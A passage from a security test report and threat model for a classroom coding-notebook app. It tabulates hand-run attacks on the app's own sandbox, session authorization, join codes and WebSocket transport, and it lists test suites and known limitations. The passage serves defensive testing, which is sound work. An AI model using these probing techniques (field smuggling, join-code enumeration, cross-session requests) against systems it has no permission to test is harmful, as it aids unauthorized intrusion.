| 16 | Compile-stage memory exhaustion (two-dimensional template recursion, ~90,000 instantiations) | ✅ `g++: fatal error: Killed signal terminated program cc1plus`, exit 1, peak 256.0 MB — the ceiling driven exactly to its bound. Died at 5.9 s, inside the 10 s compile timeout, so memory was the binding limit rather than time. Classified as a compile error, not a runtime crash. |
| 17 | Execution service unavailable (Piston container stopped) | ✅ HTTP 503 with body `{"error":"EXECUTION_UNAVAILABLE","message":"Code execution is temporarily unavailable. Please try again."}`. Verified in the network payload, not only the rendered UI. No stack trace, no `ECONNREFUSED`, no `syscall`/`errno`, no internal host or port. |

Test 5 is the one worth distinguishing: a DNS failure alone would be consistent with a blocked resolver and working routes. `ENETUNREACH` on a raw IP shows the namespace has no usable interface, which is a stronger property than a firewall rule.

Test 8 was the most consequential. A writable runtime directory would allow one student to modify code that every subsequent submission imports — affecting other users, not just themselves.

### Phase 3a — sessions, identity and ownership

Run by hand against a live server: one teacher (the owner) and two students, Alice and Bob. Every attack is issued the way the attacker's own client would issue it, carrying Alice's real token — nothing here is a unit test standing in for a request. Where a refusal could plausibly have been returned by a handler that nevertheless wrote, the victim's state is read back afterwards, because a status code is not by itself evidence that nothing changed.

| # | Attack | Result |
|---|---|---|
| A1 | Student reads the roster — `GET /sessions/:id/participants` | ✅ 403 `FORBIDDEN`, "Only the session owner can do this." |
| A2 | Alice reads Bob's workspace — `GET …/participants/<bob>/workspace` | ✅ 403. The one route that takes a participant id, refused for a non-owner. |
| A3 | Alice reads **her own** workspace through the teacher's participant route | ✅ 403. Owner-only for every id, including the caller's own — Alice has a route that needs no id at all. |
| A4 | Student sends `session/setLanguage` | ✅ 403. The language is a property of the session, so changing it is the owner's. |
| A5 | Action body with `role: 'teacher'` added | ✅ 400 `INVALID_REQUEST`. `.strict()` rejects the field rather than dropping it. |
| A6 | Action body with `participantId` added | ✅ 400 `INVALID_REQUEST`. |
| A7 | `cell/edit` naming a cell id shared with the teacher and with Bob | ✅ 200 — and it landed only in Alice's fork. Teacher and Bob still show `4e841342-…` carrying `print("hello, opcode")`, confirmed in the console **and** on screen. |
| A8 | Student sends `DELETE /sessions/:id` | ✅ 403. |
| A9 | Cross-session read — Alice's valid token, a different session's id in the URL | ✅ 404, "This session does not exist, or you are not part of it." The same body an unknown token receives. |
| A10 | `language` supplied in the execute body | ✅ 400. The session decides what runs. |
| A11 | Inspect the issued token | ✅ 43 base64url characters (32 bytes) and nothing readable in it — no role, no session id, no participant id. |
| A12 | Read the student's own session view | ✅ `role` present, `joinCode` absent. |
| A13 | Enumeration — well-formed wrong codes submitted in a loop | ✅ Ten identical `JOIN_FAILED` 404s, then 429, "Too many failed attempts." A **correct** code submitted while rate-limited: still 429. |
| A14 | Owner ends the session, then a student uses their token | ✅ Alice's token 404s immediately. |

**A7 is the row that matters**, and it is the only attack here that succeeds by design. The request is legitimate, the id is real, the response is 200 — and the control is not whether the write happened but *where it landed*. That is why the shared-cell-id decision is written down as a precondition rather than left as an implementation detail: if forks ever start regenerating ids, this attack stops being meaningful while continuing to pass.

**A3 and A9 are the two easiest to get subtly wrong.** A3 tempts an "of course you may read your own" branch, which exists only to make the dangerous path reachable by more callers. A9's intuitive answer is 401 or 403, and both would confirm that the session id in the URL is real — turning every legitimate token into a session-enumeration tool.

**A13's last clause is worth reading twice.** `skipSuccessfulRequests` skips *counting* a success; it does not refund what came before, so a lucky hit cannot buy back a burned budget. The cost of that direction is real and is recorded under **Known limitations**.

#### Two notes from running it

- **`.strict()` earned its keep on the attacker's own typo.** The `cell/edit` field is `id`, not `cellId`; the first attempt used the wrong name and the response said `Unrecognized key: "cellId"` immediately. That is precisely the behaviour the schema comment claims for a smuggled field — fail loudly at the edge rather than succeed with the extra field quietly dropped — demonstrated on a benign mistake rather than a malicious one.
- **A missing field is not named.** `z.flattenError` is applied at the top level, so an issue *inside* `action` collapses onto that one key and arrives as `Invalid input: expected string, received undefined` with no path. Unrecognised keys survive the flattening (which is why the point above worked); missing ones do not. Recorded as a limitation rather than fixed.

### Phase 3b-i — the real-time transport

Run by hand against a live server with three browsers: the teacher, and two students, Alice and Bob. Every connection attempt is actually made — nothing here reads the middleware and reasons about what it would do — and the payload audits are performed on captured traffic in a student's own console.

`window.__opcodeRealtime` is a development-only handle that exposes the live socket and opens fresh ones. It grants nothing: it takes a token the holder already has, and `session-token.ts` already accepts in writing that any script on the page can read that token. It exists so these attacks can be *executed* rather than described. It is compiled out of production builds — see the NODE_ENV note under **Known limitations**.

| # | Attack | Result |
|---|---|---|
| S1 | Connect with no auth payload | ✅ `SESSION_NOT_FOUND` |
| S2 | Connect with a garbage token | ✅ identical |
| S3 | Connect with a valid token but another session's id | ✅ identical |
| S3b | Handshake carrying `role: 'teacher'` | ✅ identical — `.strict()` refuses the extra key rather than dropping it |
| S4 | Connect with a token whose session has ended | ✅ identical. **S1–S4 are byte-identical**, so a handshake cannot be used to learn whether a session exists. |
| S5 | Student emits `session/setLanguage` over their socket | ✅ `FORBIDDEN`; the language everyone else sees is unchanged |
| S6 | Student emits `roster:resync` | ✅ `FORBIDDEN`, and no roster is delivered — the refusal is not the point, not enumerating the class is |
| S7 | Student emits an action carrying `participantId` | ✅ `INVALID_MESSAGE` — refused, not ignored |
| S8 | Student emits `cell/edit` on a cell id shared with the teacher | ✅ applied to their own fork only; teacher's canonical document unchanged on reload |
| S9 | Duplicate tab, type in one | ✅ the other follows; neither applies its own edit twice |
| S10 | Go offline, type, restore | ✅ banner shown; the typed text is offered back rather than lost (see below) |
| S11 | Loop `session:resync` | ✅ refused past the budget, and the client does not retry into a flood (T9) |
| S12 | Inspect WS and polling request URLs | ✅ the token appears in no URL — it travels in the CONNECT packet body |
| S13 | Teacher ends the session | ✅ every student tab drops to the gate with no refresh |
| **S14** | **Fan-out scoping** — Bob edits his fork with Alice recording every event via `onAny` | ✅ **Alice receives nothing.** Zero events, DOM unchanged. Then the teacher edits: Alice's `canonical:changed` payload carries exactly `rev` and `action`, with no `participantId`, `displayName`, `tokenHash`, `workspaces`, `joinCode` or `online`, and no trace of Bob's text. |
| **S15** | **Churn** — 20 reconnections, then 20 independent connections opened and closed | ✅ client listener count 17 → 17; teacher's roster shows 3 entries, 3 unique, no duplicates and nobody stuck online. |

**S14 is the first push-model attack in this document, and it is the one the earlier phases could not have run.** Every Phase 3a attack was pull-model: ask for something, be checked, be answered. A push transport inverts that — the server decides who receives what, and a student who receives something they should not need never have asked for it. So the test records *every* event with `onAny` rather than checking known event names, because "no event of any kind" is only verifiable if you also record the ones you did not think to look for.

**S14 also found a real defect, and the way it was found is the point.** One teacher edit arrived at Alice as **two** `canonical:changed` events, rev 3 and rev 4, carrying byte-identical text including an identical `Date.now()` timestamp — which is what ruled out two manual runs and identified it as one action producing two writes. Monaco's `onDidChangeModelContent` does not distinguish a keystroke from a programmatic `setValue`, so applying a remote change was being reported back up as a local edit and written straight to the server. It self-limited after one round trip, so it never looked like a loop; it looked like every remote change costing an extra revision.

That is a **correctness** bug rather than a security one, and it is rated as such. Its real consequence is two tabs: the receiving tab wrote the change back *as its own*, so a person typing in one tab could lose an update to the other tab's echo of older text. Fixed with a guard around the programmatic write, regression-tested in a real browser, and the test verified to fail without it.

**An earlier S14 run was a false pass and is recorded because of what it teaches.** The first version of the snippet read cell ids from a `data-cell-id` DOM attribute that does not exist. Both edits were therefore emitted with invalid ids, both were rejected by Zod, and Alice correctly observed nothing — an empty result that looked exactly like a clean pass. **A negative result is only evidence if the thing it is the absence of was actually attempted.** The corrected snippets read ids off the socket and log accept/reject explicitly, so a silent rejection cannot masquerade as a passed test again.

**S15's third step failed silently, and that is how T9 was found.** Twenty reconnections spent two resyncs each against a twelve-per-minute budget; everything past the twelfth was refused, and the client answered each refusal with another resync. The full analysis is under T9.

**On S10 — offline edits are no longer lost.** The Phase 3b-i design accepts that a client cannot write while disconnected and that the server's snapshot is authoritative on reconnect. What was unacceptable was the *discard path*: the text was dropped from the reducer, and Monaco's `setValue` destroys the undo stack along with the content (`textModel.js`, `_commandManager.clear()` under the comment "Destroy my edit history and settings"), so not even Ctrl+Z could reach it. A student on bad wifi lost work with a banner as the only warning. Text this client can prove it failed to send is now kept in a bounded per-cell slot and offered back; the whole path is exercised with real keystrokes in a browser.

### Automated coverage

The attack run above is the evidence; the suite is what keeps it true after the next change. `npm test` in `server/` — **14 files, 187 passing, 1 skipped**, the skip being the `REQUIRE_PISTON=1` guard that only runs when that variable is set and exists so a misconfigured pipeline cannot skip its way to green. `npm test` at the root — **6 files, 94 passing, 4 skipped**, the skips being browser and API preflight guards.

Every negative test attempts an actual violation and asserts both the refusal and that nothing moved:

- **`session-authz.test.ts`** — the authorization suite, and the mirror of the table above. Each document action is attempted by a student against a cell id shared with the teacher and with the other student, then *both* victims' documents are read back. It opens with a test asserting that forks share cell ids: not a security property but the precondition for everything after it, failing loudly if that ever changes, because the rest of the file would keep passing while no longer testing anything.
- **`session-join.test.ts`** — that an unknown code and an ended session are byte-identical, that the failure body names no reason at all, that a malformed code is a distinct 400, that lowercase and hyphenated codes are rejected rather than normalised, that the alphabet excludes every ambiguous glyph, and that draws are neither repeating nor biased toward the front of the alphabet.
- **`session-ratelimit.test.ts`** — the tiers, and that a success does not clear an attacker's accumulated failures.
- **`join-code-strength.test.ts`** — the arithmetic tripwire. Needs nothing running.
- **`session-expiry.test.ts`** — that expiry is enforced on read with the sweeper never running, that activity postpones it but cannot postpone the absolute cap, and that a reaped session takes its join code and every issued token with it.
- **`session-store.test.ts`** — the store contract, including the copy-on-both-sides behaviour that keeps a Redis swap from silently losing writes.

Phase 3b-i adds six server suites and four on the client:

- **`socket-handshake.test.ts`** — every refusal actually attempted against a live socket: no token, bad token, a valid token for another session, an ended session, a payload carrying `role` or `participantId`, an array-shaped session id. Refusals are collected as a set and compared, so the suite fails if any future case is given its own message — which is how an oracle gets reintroduced: not by someone deciding to leak, but by someone adding a helpful error.
- **`socket-authz.test.ts`** — T3 over the transport it was originally written about. Each attempt is followed by reading *both* victims — the canonical document and the other student's fork — back over HTTP, because a refusal that left the document changed anyway would pass a test that only checked the refusal.
- **`socket-broadcast.test.ts`** — the load-bearing test is the first one, and it is not about sockets: a teacher who edits over **HTTP** must still push to the class. That is what proves the broadcast comes from the event bus inside `applyAction` rather than from the socket handler — the difference between "both write paths announce" and "the new one does, and the old one went quiet", which no amount of socket-to-socket testing would reveal.
- **`socket-two-tabs.test.ts`** — one participant, several connections: both accepted, both in the participant room, the same `actionId` delivered to each, and presence counting participants rather than connections so a second tab does not make the roster flicker.
- **`socket-reconnect.test.ts`** — that a reconnection is answered with a snapshot and never a replayed backlog, that a fork's revision is its own sequence, and that a student's divergence survives a reconnect while the teacher moves on.
- **`socket-limits.test.ts`** — the anti-drift test: both transports driven to their refusal point, with the counts compared. It fails if either side is given its own hardcoded number.
- **`realtime-listeners.test.ts`** *(client)* — the leak counter, including the case it exists for: the same handler subscribed twice needs two removals. A registry that deduplicated by function identity would report a healthy zero while a live handler was still attached.
- **`notebook-lifecycle.test.ts`** *(client, extended)* — listener count invariant across a cell mount/unmount cycle, and **zero** after the session ends and the tree unmounts, read through a reference captured before teardown.
- **`student-sync.test.ts`** *(client)* — the student half in a real browser: the canonical pane renders and updates live, the student's own copy is untouched by a teacher edit, the pane contains no Monaco instance, a sibling tab's edit is applied once rather than echoed back, offline text is offered back after resync, and exhausting the resync budget does not start a flood.
- **`no-dev-globals.test.ts`** *(client)* — builds the real bundle and greps it for the dev-only handle. It runs the build with `NODE_ENV=test` **on purpose**: that is the value that used to ship the handle, so passing under it is what proves the guard no longer depends on the environment.

### Not yet verified

| Attack | Status |
|---|---|
| Prompt-injection suite | Not applicable until Phase 5. |
| Socket-level authorization | ✅ **Verified in Phase 3b-i** (S1–S15). The handshake resolves a connection to a participant once and every authorization decision is keyed on that participant; the socket layer contains no authorization check that does not already exist in 3a. |
| Session expiry against live sockets | **Not verified, and known to be wrong.** Ending a session drops its sockets (S13); *expiry* does not. See **Known limitations**. Not hand-testable at a four-hour TTL; it needs an injected clock or a shortened TTL in a suite. |
| Rescue buffer against a real network drop | Partially. The offline path is exercised in a browser by dropping the socket programmatically. A sleeping laptop, a captive portal and a buffering proxy are untested. |
| Concurrent write ordering under a shared store | Not exercised. Per-session serialisation is in place and correct within one process; the Redis compare-and-set it is designed to become has not been written, so the property it protects has only been reasoned about, not tested under real contention. |
| Aggregate concurrency | Not exercised. Every limit in this document has been verified against one job at a time; nothing has been run with more than a handful of simultaneous jobs, so the ceiling described under T2 is arithmetic rather than a measurement. |

---

## Execution-pipeline correctness fixes (non-security)

Two Phase 2 bugs are worth recording here even though neither is a threat mitigation — they affect whether the system reports results *accurately*, which the rest of this document assumes as a baseline.

- **Doubled file extensions.** Piston's own gcc and Java run scripts append an extension to whatever filename is sent (`main` → `main.cpp`), rather than replacing one. Sending `main.cpp` produced `main.cpp.cpp` on disk, corrupting compiler diagnostics. Fixed by sending the bare filename and letting Piston add the extension. Python and JavaScript were unaffected (they pass the name straight through).
- **Java compile errors mislabeled as runtime crashes.** Piston has no separate compile script for Java — `javac` runs at launch, so a syntax error arrived as runtime stderr with `compileFailed: false`, and was displayed to the student as a program crash rather than a compile error. Fixed by detecting `javac`'s `error: compilation failed` marker in launch output, gated on a non-zero exit code (a program that prints similar text but exits cleanly demonstrably compiled and is left alone).

## Known limitations

- **Execution concurrency is not bounded by the application.** Piston runs jobs in parallel up to `max_concurrent_jobs` and queues beyond it, so the ceiling is Piston's default rather than a number this application chose. The arithmetic under T2 shows a single classroom can reach it. A bounded queue in front of the execution service is the correct next step and is **Phase 3b-ii**, still outstanding — 3b-i was sync only, deliberately, so that two subsystems landing together could not obscure which one broke something.
- **Session state is in-memory.** Sessions, participants, tokens, join codes and every workspace live in one process's memory. Nothing survives a restart — a restart ends every classroom in progress — and this is the single thing preventing more than one server instance, since a student routed to a second instance would be told their session does not exist. `SessionStore` exists to make the Redis swap a one-file change. A scope decision, not a security control.
- **Runtime storage.** Language runtimes live on a Docker named volume rather than a host bind mount. This was a performance fix — compiles were spending ~9.5 s wall for ~0.9 s CPU on cross-filesystem header reads — but it also keeps runtime files off the host filesystem.
- **No accounts, and no per-participant revocation.** Identity is a bearer token minted at create or join, valid for exactly one session; there are no users, no passwords, and nothing that carries between sessions. Appropriate for a classroom tool with short-lived sessions, not appropriate if a session carried persistent or sensitive data. There is also no way to remove one participant — the only revocation is ending the session, which revokes everybody at once (A14).
- **Container configuration is not version-controlled.** The env vars in the `docker run` command exist only in shell history and in this document. They were silently lost once already. This is why the per-request limits in `languages.ts` are the primary enforcement mechanism and the container values are a backstop — but the backstop itself remains re-creatable only by hand. A compose file or a provisioning script would close this properly.
- **Host-layer resource limits are environment-specific.** The `.wslconfig` cap described under T2 applies to Docker Desktop on Windows. A deployment on Linux would instead constrain the Piston container directly. In both cases the constraint lives outside the application and is not enforced or verified by it.
- **A compile-stage memory kill is not reported as a memory limit.** g++ traps the kill itself and exits 1, so Piston never reports the exit code 137 that the runtime classifier keys on. The student sees g++'s own `Killed signal terminated program cc1plus`, which is accurate but does not name the limit the way the runtime case does. The peak-memory figure in the run metadata is the only direct evidence of which limit fired.
- **`MAX_STREAM_BYTES` counts UTF-16 code units, not bytes.** Identical for ASCII; a student printing CJK or emoji is truncated at fewer than 64 KB of actual bytes. The limit still functions; the name overstates its precision.
- **Unbounded concurrent sessions per address.** Session creation is capped at 10/min/IP, but nothing caps how many live sessions one address may *hold*. Against the 4-hour idle TTL that is roughly **2,400 concurrent sessions from a single address**, each holding a join code, a notebook, and room for sixty participant records. This is resource exhaustion and **not** an enumeration weakness, and the distinction is worth keeping straight: 2,400 occupied codes against a keyspace of 656,100,000,000 does not measurably improve a guesser's odds — the arithmetic under T4 already assumes 100 live sessions, generously. The fix is a concurrent-sessions-per-address cap, not a longer code.
- **Per-participant rate limiting is fairness, not abuse resistance.** It guarantees that no single student can starve the class, and it is what fixed the NAT problem Phase 2 created. It provides almost no protection against a deliberate attacker, because participants are cheap: join sixty times and you have sixty budgets. What actually bounds that is the per-session tier plus the sixty-seat cap, which is why both exist. Calling the per-participant limit a security control would overstate it by roughly a factor of sixty.
- **A burned join budget also refuses legitimate joins from the same address.** The limiter runs before the lookup, so once ten failures land, a correct code from that address is refused for the remainder of the window — verified in A13. The direction is deliberate: an enumerator must not be able to buy their budget back with a lucky hit. But the cost falls on a shared school NAT where several students mistype at once. `skipSuccessfulRequests` keeps a clean classroom at zero, so it takes a burst of genuine failures to trigger; a sharp edge rather than a routine one.
- **Session expiry does not drop live sockets, and the reap path is not serialised.** *(Phase 3b-i, unfixed — this is the largest known gap.)* Ending a session explicitly publishes `session/ended` and disconnects everyone (S13). **Expiry does not.** `publishSessionEvent` is called from `endSession` but not from `reap`, and `reap` is reached from six places of which only three sit inside the per-session write lock — the other three are `authenticate` (every handshake and every HTTP request), the three socket snapshot readers, and the background sweeper. Three consequences, all live:
  - **A silent client sits on a frozen notebook believing it is in a lesson.** Nothing is *streamed* to it — after the reap no write to that session can commit, so there is nothing to broadcast — and any client that sends something is told `SESSION_GONE` and drops to the gate. But a client that says nothing is never told, and the server holds its socket, room memberships and presence entry for the life of the process.
  - **The sweeper can be clobbered by an in-flight write.** `sweepExpiredSessions` deletes with no lock while `applyAction` may be mid-critical-section holding a copy of the whole session; if the delete lands between that read and its write-back, **the expired session is resurrected** with its join code already released. Same class as the lost update under T3, arrived at from the sweeper side.
  - **`releaseJoinCode` is unguarded.** It deletes the code unconditionally without checking that it still belongs to that session, so a double reap — the lazy check racing the sweeper — could delete a code that has since been re-claimed by a different classroom. The window is tiny on one thread against a keyspace of 656,100,000,000, but it is the "students into a stranger's classroom" failure that `claimJoinCode` is explicitly written to prevent, approached from the release side, which was never guarded.

  Moving the publish into `reap` is *not* the fix — it would place publication outside the critical section on most paths and break the commit-order-equals-broadcast-order property that justified putting the event bus in the service. The intended fix is to split detection from reclamation: `getLiveSession` returns null for an expired session (expiry-enforced-on-read, the actual guarantee, unchanged) and reclamation becomes the sweeper's alone, serialised, with an `expiresAt` re-check and the publish inside the lock. That also makes `session/ended` idempotent by construction and closes the resurrection race, at the cost of holding an expired session's memory until the next sweep — already the sweeper's documented behaviour. It wants `releaseJoinCode(code, sessionId)` to become conditional, which is the Redis-correct shape anyway. Deferred because it reaches back into Phase 3a's store contract. Full analysis in `PHASE-3B-II.md`.

- **A student cannot pull a teacher's correction into their fork.** *(Phase 3b-iii.)* Because a teacher edit never writes a student's fork, a student who has never touched cell 3 keeps the old text after the teacher fixes a typo there: the pane shows the new version, their copy shows the old, and there is no way to close the gap. The scoped design is a `fork/pullCell` action written through `applyAction` by the student's own token — no new authorization surface — but it forces a redefinition of `originalCode` from "the teacher's text at fork time" to "at my last sync point", it destroys the ability to revert to the pre-pull text, and per-cell pull cannot express deletions at all: a cell present in the fork and absent from the canonical notebook is indistinguishable between "the teacher deleted it" and "I wrote it". Deferred rather than improvised.

- **The rescue buffer covers text, not structure.** A `cell/edit` that fails to send is kept and offered back; a lost `cell/insert`, `cell/delete` or `cell/move` is not. "Restore this text" is not the right offer for a structural change and no correct offer was invented for one.

- **Real-time sync is single-instance, like everything else.** The event bus is an in-process callback registry, so two server instances would broadcast only to their own connections. This widens the existing in-memory-store limitation from "sessions do not work across instances" to "sessions and sync do not work across instances". The bus is the seam where Redis pub/sub lands, and the call sites do not change shape when it does.

- **Nothing has been tested under real network conditions, contention, or scale.** Reconnection is exercised by killing a socket programmatically — no sleeping laptop, captive portal, buffering proxy, or long-polling-only path. Per-session write serialisation remains correct within one process and untested under genuine concurrent load; sockets added a second door to the same untested corridor rather than testing it. And nothing has been run with sixty connected participants, so the fan-out cost of a canonical broadcast times sixty per teacher keystroke-flush is arithmetic, not a measurement.

- **The security principal is a participant, not a connection — and Phase 3b-i kept it that way.** One participant can hold several connections: two tabs, a reconnect, a phone alongside a laptop. 3b's sockets must resolve to a participant once at handshake and key every authorization decision on that participant. Binding checks to a socket object would re-derive identity per transport rather than looking it up, which is how an HTTP path and a socket path come to disagree about who somebody is. Recorded explicitly because the Phase 2 text for T3 said "the acting socket", and an inherited sentence is exactly how a wrong unit gets built. **This is now implemented and verified** — see T3 and S1–S15 — and is kept here as the standing constraint for every future transport rather than as an outstanding decision.
- **Validation errors do not name the offending field.** A malformed action returns `Invalid input: expected string, received undefined` with no path, because `z.flattenError` is applied at the top level and issues nested inside `action` collapse onto that one key. Unrecognised keys *are* named, which is the case that matters for smuggled authority; missing and mistyped ones are not. This is a debugging-ergonomics gap rather than a security one — the action schema is public, so naming the field would leak nothing — and it is recorded rather than changed because the fix means returning full issue paths, which is a change to the response contract and not a Phase 3a change.
- **`monaco-editor` ships a vulnerable `dompurify`.** `monaco-editor@0.56` depends on `dompurify <=3.4.12`, which carries four advisories; the most serious is [GHSA-55q2-fjhq-7xh7](https://github.com/advisories/GHSA-55q2-fjhq-7xh7) — moderate, an `IN_PLACE` hook removal leaving a detached subtree executable, i.e. XSS. npm's only offered fix is `monaco-editor@0.53.0`, a semver-major downgrade, so this is accepted rather than patched. DOMPurify sits in Monaco's markdown-rendering path — hover cards and suggest-widget documentation — which today is fed only by the local user's own document and Monaco's own bundled language definitions; program output is rendered by React outside Monaco entirely (T5). The exposure is therefore not currently reachable by one participant against another. **That is a property of how Monaco is used, not a fix, and it was re-checked in Phase 3b-i as promised.** The property was preserved deliberately rather than by luck: the student's live view of the teacher's notebook renders as React text in a `<pre>`, not as a Monaco editor, so one participant's text still never reaches another participant's Monaco instance — with a browser assertion pinning it (see T5). It must be re-checked again if the teacher is ever given a view of a student's workspace, which Phase 3a's HTTP route already allows and no UI currently uses. (The other two `npm audit` findings — `nanoid` via `vite`→`postcss`, `brace-expansion` via `eslint`→`minimatch` — are dev-tree only and reach neither the browser bundle nor the server runtime.)

- **Dev-only code is compiled out by a build flag, and that flag is the whole guarantee.** *(Build hygiene — rated deliberately low.)* `window.__opcodeRealtime` exposes the live socket and can open new ones. It grants **no capability a student does not already have**: a student can open an authenticated socket from a console with their own token regardless, and `session-token.ts` already accepts in writing that any script on the page can read that token and "can already do everything the token permits". The handle saves such a script one `sessionStorage.getItem`. What it does leak is minor internals — listener counts, connection status, the socket's manager options.

  The finding worth recording is the *mechanism*, not this payload. The guard was originally `import.meta.env.DEV`, which Vite derives from `NODE_ENV` — so "dev-only code compiles away" was a claim about the build **environment**, not about the source. A build inheriting `NODE_ENV=test` kept it true and shipped the block, which is exactly how `no-dev-globals.test.ts` first failed. It is now `__OPCODE_DEVTOOLS__`, defined from Vite's `command === 'serve'`, which has no environment input, and the bundle test runs the build under `NODE_ENV=test` on purpose so that passing proves the independence. **This generalises past this one block:** the next dev-only affordance might grant something, and nothing in its source would look different.

- **One remote change used to cost two writes.** *(Fixed in Phase 3b-i; recorded because of how it was found.)* Monaco's `onDidChangeModelContent` does not distinguish a keystroke from a programmatic `setValue`, so applying a remote change reported it back up as a local edit. Not a security issue — the echo carried text the server had just sent, through the same authorization as any other edit — but it caused a **lost update between two tabs of one participant**, since the receiving tab wrote the change back as its own. It was invisible for the whole of Phase 3a (where it made every `cell/revert` fire a redundant `cell/edit`) and only became visible once a second participant was watching the push stream. Guarded, regression-tested, and the test verified to fail without the guard.
